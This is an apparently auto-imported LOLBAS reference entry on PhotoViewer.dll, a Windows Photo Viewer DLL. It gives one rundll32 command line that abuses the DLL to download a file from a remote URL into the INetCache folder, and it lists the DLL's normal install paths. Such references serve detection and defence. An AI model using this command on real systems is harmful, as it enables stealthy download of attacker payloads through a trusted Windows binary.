---
title: "PhotoViewer.dll (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# PhotoViewer.dll

Windows Photo Viewer

## How attackers use it
- **Download** (T1105): Once executed, rundll32.exe will download the file at the specified URL to the user's INetCache folder using the Windows Photo Viewer DLL.
  `rundll32.exe "C:\Program Files\Windows Photo Viewer\PhotoViewer.dll",ImageView_Fullscreen {REMOTEURL}`

## Normal locations
- `C:\Program Files\Windows Photo Viewer\PhotoViewer.dll`
- `C:\Program Files (x86)\Windows Photo Viewer\PhotoViewer.dll`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
